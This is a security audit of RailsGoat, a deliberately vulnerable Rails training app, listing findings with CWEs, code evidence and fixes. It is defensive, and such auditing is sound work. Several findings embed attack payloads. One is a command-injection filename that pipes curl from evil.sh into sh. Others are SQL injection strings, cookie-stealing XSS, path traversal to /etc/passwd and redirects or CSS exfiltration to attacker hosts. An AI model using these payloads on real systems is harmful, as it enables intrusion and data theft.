
## Dockerfile

### [LOW] Container runs as root user
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
...
ADD . /myapp
```
- **Explanation**: The Dockerfile never creates a non-root user or issues a `USER` directive, so the application runs as `root` inside the container. If the application is compromised (e.g., via RCE in the Rails app), the attacker gains root privileges within the container, facilitating privilege escalation, tampering with the filesystem, and easier container escape depending on runtime configuration. Add a dedicated user (`RUN useradd app && USER app`).

## app/controllers/admin_controller.rb

### [CRITICAL] Broken access control – admin authorization bypassed via `admin_id` parameter
- **File**: `app/controllers/admin_controller.rb:3` and `:75-77`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check only runs when `params[:admin_id] != "1"`. Any request that omits `admin_id` entirely (nil != "1" is true — that path is protected), but more importantly any request with `admin_id=1` **skips the admin check completely**. An unauthenticated/non-admin attacker can call `dashboard`, `get_all_users`, `update_user`, or `delete_user` with `admin_id=1` and bypass authorization entirely. Additionally, `get_user` is excluded from the check unconditionally, so any user's data can be fetched via `get_user` without admin rights. Impact: full admin functionality (user enumeration, privilege escalation via `update_user`, account deletion) available to any authenticated (or possibly unauthenticated, depending on `administrative`) user.

### [CRITICAL] Mass assignment allowing privilege escalation
- **File**: `app/controllers/admin_controller.rb:39-46`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }
user.update(filtered_params)
```
- **Explanation**: `params[:user]` is passed to `update` with `to_unsafe_h`, explicitly bypassing strong parameters. Combined with the authorization bypass above (or even for a low-privileged admin-context user), an attacker can submit `user[admin]=true` to escalate any account to administrator, or overwrite `email`, `password`, or other sensitive attributes of any user by ID. Impact: complete account takeover and admin privilege escalation.

### [HIGH] SQL injection via attacker-controlled column list
- **File**: `app/controllers/admin_controller.rb:13` and `:17`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `custom_fields` returns raw parameter keys (`params.require(:field).keys`), which are joined and passed into `Analytics.hits_by_ip`, where `fields` is interpolated into the SELECT clause (typical implementation: `select(fields)`). Since hash keys are fully attacker-controlled, a request such as `?field[* FROM analytics; --]=x&ip=1.1.1.1` injects arbitrary SQL into the query. Impact: data exfiltration or manipulation of the database via the SELECT context.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Authentication bypass via `skip_before_action :authenticated`
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-287 (Improper Authentication) / CWE-306 (Missing Authentication)
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: The controller explicitly skips the global `authenticated` check, so every action in this API controller is reachable without any authentication. Any unauthenticated attacker can call `/api/v1/mobile/...` endpoints directly, bypassing the application's session-based access control for all mobile API functionality.

### [CRITICAL] Arbitrary class instantiation via user-controlled `constantize` leading to mass data exposure
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection') / CWE-200
- **Evidence**:
```
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: `params[:class]` is attacker-controlled and passed to `constantize`, allowing the attacker to instantiate any Ruby/Rails class (e.g., `User`, or dangerous classes whose `find`/`all`/`to_json` have side effects). Combined with the missing authentication, an attacker can dump arbitrary model data: `GET /api/v1/mobile/index?class=User` returns `User.all.to_json`, exposing all user records (potentially including password hashes, tokens, PII). Instantiating unexpected classes can also trigger unintended behavior (e.g., classes with destructive initializers or sensitive class methods).

### [MEDIUM] Broken access-control gate: `mobile_request?` never blocks requests
- **File**: `app/controllers/api/v1/mobile_controller.rb:4,26-32`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```
before_action :mobile_request?
...
def mobile_request?
  if session[:mobile_param]
    session[:mobile_param] == "1"
  else
    request.user_agent =~ /ios|android/i
  end
end
```
- **Explanation**: A `before_action` only halts the request if it calls `render`/`redirect` or returns false **and** uses `:if`/halt semantics — here the return value of the method is ignored as a halt condition only when it's `false`... but crucially, the check is trivially bypassable: an attacker simply sets a spoofed `User-Agent` header containing `ios` or `android` (or sets `session[:mobile_param] = "1"`). The gate provides no real access restriction, so any "mobile-only" protection it is intended to enforce is ineffective against an attacker with control over HTTP headers.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled globally
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
# Prevent CSRF attacks by raising an exception.
# For APIs, you may want to use :null_session instead.
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out and never re-enabled elsewhere in this controller, so no CSRF token verification occurs for any state-changing request. An attacker can craft a malicious page that submits forms (fund transfers, profile/email changes, admin actions) on behalf of any authenticated victim whose browser visits it, since the session cookie is sent automatically. This is the classic "sea-surf" the comment jokes about.

### [MEDIUM] Sanitization function is a no-op, enabling CSS/HTML injection
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: `sanitize_font` is exposed as a helper and returns its input completely unmodified. Any view or stored data passed through it (e.g., user-controlled "font" or style values) is rendered unsanitized, allowing injection of arbitrary CSS/HTML into pages — e.g., `background:url(javascript:...)` or exfiltration via `background:url(//attacker/?x=...)`, or breaking out of the attribute context into script execution depending on the rendering context. The function's name implies sanitization that does not exist, so callers will trust it.

### [LOW] Authentication token accepted from cookie without integrity/secure attributes
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-522
- **Evidence**:
```
User.find_by(auth_token: cookies[:auth_token].to_s) ||
```
- **Explanation**: Authentication is performed by looking up a raw, long-lived `auth_token` directly from a client-controlled cookie with no expiry, rotation, or `Secure`/`HttpOnly` guarantees shown. The token is a permanent bearer credential: any leak (XSS, logs, network interception if not forced over TLS) grants permanent account takeover, and there is no server-side invalidation mechanism evident. Combined with the disabled CSRF protection, an attacker can also set/forge this cookie via a subdomain or CSRF-based cookie-tossing to impersonate a victim.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary class instantiation and path traversal in file download
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Path Traversal) / CWE-470 (Use of Externally-Controlled Input to Select Classes)
- **Evidence**:
```
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: Both the file path (`params[:name]`) and the class (`params[:type]`) are fully attacker-controlled. `params[:type]` is passed to `constantize`, allowing instantiation of any class in the application (e.g., `File`, `String`, or arbitrary app classes) — a dangerous object-instantiation primitive. `params[:name]` is never validated or confined to the upload directory, so `name=../../config/database.yml` (or `/etc/passwd`) enables reading arbitrary files on the server via `send_file`. The bare `rescue` only redirects on exceptions, not on successful traversal. Impact: arbitrary file read, potential remote code execution depending on instantiable classes.

### [HIGH] Sensitive uploaded benefit forms stored in publicly served directory
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-538 (Insertion of Sensitive Information into Externally-Accessible File or Directory)
- **Evidence**:
```
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*")
```
- **Explanation**: Uploaded benefit forms (PDFs, IDs, etc.) are saved under `public/data`, which Rails serves statically without authentication. Any unauthenticated user who guesses or enumerates file names can download other users' benefit documents directly, bypassing the controller's access control entirely. Files should be stored outside `public/` and served through an authenticated controller.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of attacker-controlled data with Marshal
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `user` parameter is deserialized with `Marshal.load` on attacker-supplied base64 input. Crafted Ruby object payloads (e.g., embedding `Gem::Spec`/`ERB` gadget chains) achieve remote code execution. Additionally, the deserialized object is saved directly (`user.save!`), so an attacker can supply a fully constructed `User` object (with chosen `id`/email) and set its password, taking over any account without a token.

### [HIGH] Predictable password reset tokens (MD5 of user ID and email)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640 / CWE-327
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is just the user's ID plus an unsalted MD5 of their email — both values an attacker can compute or guess (IDs are sequential, emails are often known). No secret, randomness, or expiry is involved, so anyone can forge a valid reset token for any user and reset their password via `confirm_token`/`reset_password`.

### [MEDIUM] Reflected XSS via `html_safe` on user input
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-controlled `email` parameter is interpolated into the flash message and marked `html_safe`, bypassing Rails output escaping. A victim clicking a link like `?email=<script>...</script>` gets arbitrary JavaScript executed in the application's origin (session theft).

### [LOW] User enumeration via differential responses
- **File**: `app/controllers/password_resets_controller.rb:30-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
@user = User.find_by_email(params[:email]) unless params[:email].nil?
if @user && password_reset_mailer(@user)
```
- **Explanation**: The success/error flash messages differ depending on whether the email exists, allowing attackers to enumerate registered email addresses.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control (IDOR) in `destroy` — any user can delete any pay record
- **File**: `app/controllers/pay_controller.rb:28-36`
- **CWE**: CWE-639
- **Evidence**:
```
pay = Pay.find_by_id(params[:id])
if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up by ID without scoping to `current_user` (e.g., `current_user.pay.find_by_id`). Any authenticated user can delete another user's direct-deposit record by iterating over IDs.

### [HIGH] Decryption oracle endpoint — arbitrary ciphertext decrypted and returned without authorization
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-200
- **Evidence**:
```
decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
respond_to do |format|
  format.json { render json: {account_num: decrypted || "No Data" } }
end
```
- **Explanation**: The endpoint decrypts any attacker-supplied value and returns the plaintext with no check that the value belongs to `current_user` (and no apparent restriction on who may call it). An attacker who obtains encrypted bank account numbers (e.g., from the `show` endpoint, database dump, or logs) can submit them here to recover plaintext bank account numbers.

### [MEDIUM] Sensitive bank account data exposed via JSON without masking
- **File**: `app/controllers/pay_controller.rb:22-26`
- **CWE**: CWE-359
- **Evidence**:
```
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` serializes all attributes of the pay record, including the (encrypted) bank account and routing numbers, with no attribute filtering. Combined with the decryption endpoint above, this leaks full financial data to any authenticated user about their own record — and the unfiltered serialization pattern risks exposure if `current_user` scoping changes or is bypassed.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12,26`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The user-controlled `url` parameter is passed directly to `redirect_to` after successful login. An attacker can craft a phishing link such as `https://victim.app/sessions/new?url=https://evil.example.com` (also propagated to `new` via `@url`); after the victim authenticates, they are redirected to the attacker-controlled site, enabling credential-harvesting phishing campaigns that leverage trust in the legitimate domain. The value should be validated against a whitelist of relative paths (e.g., `path.start_with?("/") && !path.start_with?("//")`).

## app/controllers/tutorials_controller.rb

### [MEDIUM] ReDoS via user-controlled input matched against catastrophic-backtracking regex
- **File**: `app/controllers/tutorials_controller.rb:18-45`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
email = params[:email]
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
is_valid = email =~ email_pattern
```
- **Explanation**: The endpoint is unauthenticated (`skip_before_action :authenticated`) and applies a regex with nested/overlapping quantifiers to attacker-supplied input. A crafted email string (e.g., a long run of `a.` characters before `@`) triggers catastrophic backtracking, consuming CPU per request. Even with Rails 8's default `Regexp.timeout = 1`, an attacker can issue many concurrent requests to exhaust worker threads/CPU and deny service to other users.

### [MEDIUM] ReDoS via nested quantifiers `(a+)+` on unauthenticated endpoint
- **File**: `app/controllers/tutorials_controller.rb:52-61`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
username = params[:username]
username_pattern = /^(a+)+$/
is_valid = username =~ username_pattern
```
- **Explanation**: The canonical exponential-backtracking pattern `(a+)+` is applied directly to user input on an unauthenticated endpoint. Input like `"a" * 30 + "!"` causes exponential backtracking (capped at 1s by `Regexp.timeout` in Rails 8, but still burning a full second of CPU per request). Repeated requests amplify this into a cheap CPU-exhaustion DoS against the application server.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter is interpolated directly into the SQL string. An attacker can send `user[id]=' OR '1'='1` (or a UNION/subquery payload) to match arbitrary rows, bypassing the intended lookup. Since the matched user is then updated (including password), this can be chained into account takeover of any user. Must use parameterized lookup: `User.find_by(id: params[:user][:id])`.

### [HIGH] Broken access control — any authenticated user can update any account
- **File**: `app/controllers/users_controller.rb:26-36`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The `update` action never verifies that the targeted `user` is `current_user`. Any authenticated user can submit a request with another user's `id` and change that user's email, name, or password (and via the mass-assignment issue below, their admin flag), leading to full account takeover.

### [HIGH] Mass assignment of `admin` attribute
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The `admin` attribute is explicitly permitted on a user-controlled update. Any attacker can set `user[admin]=true` in the request to escalate their own account to administrator privileges.

### [MEDIUM] Unrestricted mass assignment on registration
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` allows every model attribute through on user creation. An attacker can register with `user[admin]=true` (or set any other sensitive attribute such as internal flags) to create an administrator account from the public signup endpoint.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference / Broken Access Control on user work info
- **File**: `app/controllers/work_info_controller.rb:4-8`
- **CWE**: CWE-639
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller loads any user record based on a client-supplied `user_id` without verifying that it matches the currently authenticated user (e.g., `current_user`). The only restriction is that the target must not be an admin. Any authenticated user can enumerate other users' IDs and view their work information (IDOR), leading to unauthorized disclosure of sensitive employee data. The check should be `@user = current_user` or enforce an authorization check such as `authorize @user`.

## app/models/benefits.rb

### [HIGH] Path traversal / arbitrary file write via unsanitized upload filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` is attacker-controlled (multipart upload filename). A crafted filename like `../../config/initializers/evil.rb` escapes `public/data`, letting an attacker overwrite arbitrary files writable by the app user (e.g., Rails initializers), leading to remote code execution on next boot or defacement of public assets.

### [CRITICAL] OS command injection in backup via shell command interpolation
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The filename is interpolated into a string passed to `system` (shell invocation). A filename such as `x; curl http://evil.sh | sh; #` results in arbitrary command execution as the application user. Even without shell metacharacters, the path traversal above means the `cp` source/destination are attacker-controlled. Use `FileUtils.cp` with a sanitized/basename'd filename instead.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:45,55`
- **CWE**: CWE-328 / CWE-916
- **Evidence**:
```
if user.password == Digest::MD5.hexdigest(password)
...
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: Passwords are stored as unsalted MD5 digests. MD5 is fast and unsalted, so attackers who obtain the password hash database can crack passwords at billions of guesses per second using rainbow tables or GPU brute-forcing. A slow, salted KDF (bcrypt, Argon2) should be used instead.

### [LOW] User enumeration via distinct authentication error messages
- **File**: `app/models/user.rb:44,48`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
...
raise "Incorrect Password!"
```
- **Explanation**: The authenticate method returns different error messages for nonexistent accounts versus wrong passwords, allowing an attacker to enumerate valid email addresses on the login endpoint.

## app/models/work_info.rb

### [HIGH] Hardcoded/static encryption key for sensitive data (SSN)
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The AES key used to encrypt SSNs comes from a single global constant `KEY` shared by all records, typically defined in a config/initializer or source-controlled file. Anyone with access to the codebase, a config leak, or a repository dump can decrypt every user's SSN in the database. Keys should be per-record/random and stored in a KMS or secrets manager, not in application code.

### [HIGH] Unauthenticated CBC encryption (malleable ciphertext / padding oracle)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327 (Broken or Risky Cryptographic Algorithm — CBC without integrity protection)
- **Evidence**:
```
aes = OpenSSL::Cipher.new(cipher_type)
aes.decrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
aes.update(self.encrypted_ssn) + aes.final
```
- **Explanation**: `aes-256-cbc` is used with no MAC (no HMAC/GCM). CBC ciphertext is malleable: an attacker who can write `encrypted_ssn` (e.g., via SQL injection or a compromised DB read/write) can perform bit-flipping to alter decrypted plaintext, and padding-oracle-style attacks are possible if decryption errors are distinguishable. Use AES-GCM or encrypt-then-MAC.

### [MEDIUM] SSN stored in plaintext — encryption callback disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312 (Cleartext Storage of Sensitive Information)
- **Evidence**:
```
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` hook is commented out, so any value assigned to `SSN` is persisted in plaintext in the database. A database compromise, backup leak, or SQL injection exposes all users' SSNs directly. (Also, `encrypt_ssn`/`decrypt_ssn` use `self.SSN`/`self.encrypted_ssn` inconsistently with the commented-out hook, indicating the encryption path is not reliably enforced.)

### [LOW] Key truncated by character slice instead of proper KDF
- **File**: `app/models/work_info.rb:15`
- **CWE**: CWE-326 (Inadequate Encryption Strength) / CWE-916
- **Evidence**:
```
aes.key = key[0..31]
```
- **Explanation**: The 256-bit key is derived by slicing the first 32 characters of a shared secret rather than using a KDF (PBKDF2/HKDF) with a salt. If `KEY` is shorter than 32 bytes or human-chosen, effective entropy is reduced; a KDF would also allow per-record key derivation.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is user-supplied (set at signup or via account settings). Calling `html_safe` bypasses Rails' output escaping, so a value like `<img src=x onerror=alert(document.cookie)>` is rendered as raw HTML in every page's header for the victim. Since it's stored, an attacker can persist the payload and execute arbitrary JavaScript in the sessions of other users (e.g., admins) who view the header, enabling session hijacking or actions on their behalf.

## app/views/sessions/new.html.erb

### [HIGH] Reflected XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```
var paramValue = decodeURIComponent(hashParam.split('=')[1]);
// VULNERABLE: Directly writing user input to DOM
document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: The value of the URL fragment (`location.hash`) is attacker-controlled, decoded, and concatenated directly into `document.write`, injecting it as raw HTML/JavaScript into the DOM. Since fragments are not sent to the server, this is a DOM-based XSS that bypasses any server-side filtering. An attacker crafts a link like `https://site/sessions/new#lang=<img src=x onerror=alert(document.cookie)>` (URL-encoding the payload) and sends it to a victim; the injected script executes in the context of the application origin, enabling session/cookie theft, credential harvesting on the login page, or keylogging.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic secrets in source code
- **File**: `config/initializers/constants.rb:2-3`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A token salt and an encryption IV are hardcoded in the repository. Anyone with source access (leaked repo, ex-employee, public exposure) can forge access tokens (the salt defeats token-signing/hashing) and, since the IV is fixed, decrypt or craft ciphertexts encrypted with this scheme. Secrets must be injected via environment variables or a secrets manager (e.g., Rails credentials), and rotated since they are now exposed in version history.

## config/initializers/key.rb

### [LOW] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded in the repository. Anyone with access to the source code (public repos, leaked repos, former employees, CI logs) obtains the key, allowing decryption of any data it protects or forgery of tokens signed with it. Note that in production the constant is never defined, so any code referencing `KEY` will raise `NameError` — but the hardcoded value itself is the concrete weakness. Mitigation: load keys from environment variables or Rails encrypted credentials in all environments.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie accessible to JavaScript (httponly disabled)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, allowing client-side JavaScript to read it. Any XSS vulnerability in the application (or injected third-party script) can exfiltrate the session cookie, enabling full session hijacking. The session cookie should have `httponly: true` (the default) so it is inaccessible to JavaScript.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated, EOL base image with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 (released late 2019) reached end-of-life in April 2022 and does not receive security patches. The pinned base image carries numerous known CVEs in the Ruby runtime and the Debian packages installed at line 2 (which are never upgraded via `apt-get upgrade`). An attacker can exploit publicly known vulnerabilities in the runtime/dependencies. The image should be rebuilt on a supported Ruby version with updated OS packages.
